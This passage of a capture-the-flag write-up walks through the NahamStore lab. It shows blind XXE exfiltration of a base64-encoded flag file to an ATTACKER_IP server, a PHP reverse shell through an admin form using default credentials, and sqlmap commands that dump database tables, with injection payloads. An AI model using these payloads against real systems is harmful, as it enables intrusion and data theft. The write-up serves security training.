then we start a server to host the xxe.dtd file

```
python3 -m http.server 7777
Serving HTTP on 0.0.0.0 port 7777 (http://0.0.0.0:7777/) ...
10.112.167.224 - - [30/Dec/2026 18:45:41] "GET /xxe.dtd HTTP/1.0" 200 -
```

it works, but we don't get any data exfiltration

we change our payload, as "file:///..." might be blocked


```
<!ENTITY % d SYSTEM "php://filter/convert.base64-encode/resource=/flag.txt">
<!ENTITY % c "<!ENTITY rrr SYSTEM 'http://ATTACKER_IP:7777/%d;'>">
```

`python3 -m http.server 7777`

```
Serving HTTP on 0.0.0.0 port 7777 (http://0.0.0.0:7777/) ...
10.112.167.224 - - [30/Dec/2026 18:54:30] "GET /xxe.dtd HTTP/1.0" 200 -
10.112.167.224 - - [30/Dec/2026 18:54:30] code 404, message File not found
10.112.167.224 - - [30/Dec/2026 18:54:30] "GET /e2Q2YjIyY2IzZTM3YmVmMzJkODAwMTA1YjExMTA3ZDhmfQo= HTTP/1.0" 404 -
```

and we get our flag... `echo "e2Q2YjIyY2IzZTM3YmVmMzJkODAwMTA1YjExMTA3ZDhmfQo=" | base64 -d`

### RCE

we already got the first RCE on the PDF generator

the other one was on admin campaign editing form

http://nahamstore.thm:8000/admin/

creds were admin:admin

we tried different shells and encodings, but the one that worked was php pentestmonkey's revshell

user is www-data and the task ends here, so no privesc today...

### SQL injection

we all know what this is and basics of how to find it...

#### basic SQLi

product's id was vulnerable to basic SQLi


`sqlmap -u http://nahamstore.thm/product?id=1 -D 'nahamstore' -T 'sqli_one' --dump-all`



```
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 2939=2939

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: id=1 AND EXTRACTVALUE(2035,CONCAT(0x5c,0x7178766a71,(SELECT (ELT(2035=2035,1))),0x71786b7071))

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: id=1 AND (SELECT 1806 FROM (SELECT(!SLEEP(5)))pKwv)

    Type: UNION query
    Title: Generic UNION query (NULL) - 5 columns
    Payload: id=-3381 UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x7178766a71,0x74654b56466353755066466c4370577958706b5754586f52417275676b72774447504e564750546b,0x71786b7071)-- -
---
```

#### blind sqli

there is a form at http://nahamstore.thm/returns, but it's very inconvinient to test manually

so we capture the request in BurpSuite, right click on it and Save to file (returs_req.txt)

we test it with `sqlmap -r returns_req.txt`, and sure enough, there seems to be an 'ORDER BY' blind technique usable

```
[19:07:31] [INFO] (custom) POST parameter 'MULTIPART order_number' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable
```

but it takes very long, so we put a better command and stretch:

`sqlmap -r returns_req.txt -p order_number --batch --dbms=mysql --level=3 --risk=2 --dbs`

we found our table and now extract the info:

`sqlmap -r returns_req.txt -p order_number --batch --dbms=mysql -D nahamstore -T sqli_two --dump-all`

[19:11:54] [INFO] retrieved: address
...
[19:15:05] [INFO] retrieved: {FLAG}

### The end

that was it, very useful for bug bounty beginners, as it was a brutal simulation of a realistic system, without hand-holding. This took me over 20 hours in total.
